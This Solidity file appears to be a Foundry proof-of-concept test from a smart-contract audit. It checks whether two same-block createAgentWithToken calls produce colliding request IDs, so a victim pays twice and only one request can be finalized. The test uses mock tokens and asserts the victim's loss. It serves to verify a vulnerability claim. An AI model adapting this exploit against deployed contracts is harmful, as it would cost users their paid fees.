// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L10_r2 is ExhibitHarness {
    uint256 constant COST = 1e18;
    address constant FEE_WALLET = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;

    address victim;
    uint256 victimBefore;
    bytes32 rid1;
    bytes32 rid2;
    bool samePidOk;

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        victim = makeAddr("victim205");
        mockToken.mint(victim, 10 * COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _protocol(FEE_WALLET);
        victimBefore = mockToken.balanceOf(victim);
    }

    function _create(address who, bytes32 pid, string memory url) internal returns (bytes32) {
        vm.prank(who);
        return blueprint.createAgentWithToken(pid, "prop205", address(0), url, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1); // both creates must land in the same block
        _setup();

        bytes32 pidA = bytes32("project-205-a");
        bytes32 pidB = bytes32("project-205-b");

        // 1) victim creates first agent request and pays the fee
        rid1 = _create(victim, pidA, "https://server1");

        // 2) claimed attack: same projectId + same proposal, different serverURL, same block.
        //    If reachable, index=0 makes the second requestID collide with and overwrite the first.
        try blueprint.createAgentWithToken(pidA, "prop205", address(0), "https://server2", address(mockToken))
        returns (bytes32 r) {
            rid2 = r;
            samePidOk = true;
        } catch {}

        bytes32 pidUsed2 = pidA;
        if (!samePidOk) {
            // closest reachable variant: distinct projectId, same block, same user, same proposal
            rid2 = _create(victim, pidB, "https://server2");
            pidUsed2 = pidB;
        }

        // Harmful outcome: the two paid requests share one requestID (overwrite)
        assertEq(rid1, rid2, "no requestID collision: second request was not overwritten");

        // Victim paid twice but only one request can ever be finalized
        assertEq(mockToken.balanceOf(victim), victimBefore - 2 * COST, "victim did not pay for both requests");

        // Finalization: first worker accepts the surviving requestID
        vm.prank(workerAddress);
        bool accepted = blueprint.submitDeploymentRequest(pidA, rid1);
        assertTrue(accepted, "submitDeploymentRequest failed for surviving request");

        // The second (overwritten) request can no longer be accepted by anyone
        vm.prank(workerAddress);
        try blueprint.submitDeploymentRequest(pidUsed2, rid2) returns (bool acc) {
            assertFalse(acc, "overwritten request still acceptable: no loss");
        } catch {}

        // Deployment list contains the duplicated (collided) requestID twice
        (, , bytes32[] memory deps) = blueprint.getProjectInfo(pidA);
        assertTrue(deps.length >= 2, "expected two deployment list entries");
        assertEq(deps[0], deps[1], "deployment list entries should be the collided requestID");
    }
}
